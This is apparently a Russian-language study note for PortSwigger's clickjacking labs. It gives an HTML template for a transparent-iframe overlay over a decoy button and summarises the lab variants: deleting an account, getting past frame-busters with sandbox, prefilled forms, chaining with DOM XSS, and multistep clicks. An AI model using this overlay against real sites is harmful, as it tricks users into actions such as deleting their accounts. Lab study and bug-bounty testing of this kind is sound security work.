---
tags: [portswigger, clickjacking]
status: reference
note: reference-разбор (не verified-live) — требует exploit-сервер/браузер; сверить на лабе
updated: 2026-10-27
---

# Clickjacking — PortSwigger (все лабы)

> [!info] Связка: [[🧠 Methodology#🖼️ Clickjacking (⚠️ scope)|чеклист Clickjacking]]. ⚠️ На BB: только sensitive action; иначе OOS.

Шаблон exploit-страницы (iframe + прозрачный оверлей):
```html
<style>
 iframe{position:absolute;opacity:0.0001;z-index:2;width:500px;height:700px;}
 .decoy{position:absolute;z-index:1;top:THETApx;left:LEFTpx;}
</style>
<div class="decoy">Click me</div>
<iframe src="https://TARGET/my-account"></iframe>
```
- **Basic** — выровнять decoy-кнопку под «Delete account».
- **With frame busting** — обойти слабый JS frame-buster (`sandbox="allow-forms"` без `allow-scripts`/`allow-top-navigation` отключает скрипт-бастер).
- **Prefilled form input** — передать значение через query (`?email=...`) → кликджек по кнопке submit.
- **With DOM XSS** — скомбинировать: iframe на страницу с reflected DOM-XSS, кликджек триггерит payload.
- **Multistep** — два выровненных клика подряд.

> [!tip] Условие валидности: отсутствуют `X-Frame-Options`/`frame-ancestors` на странице с **state-changing** действием.
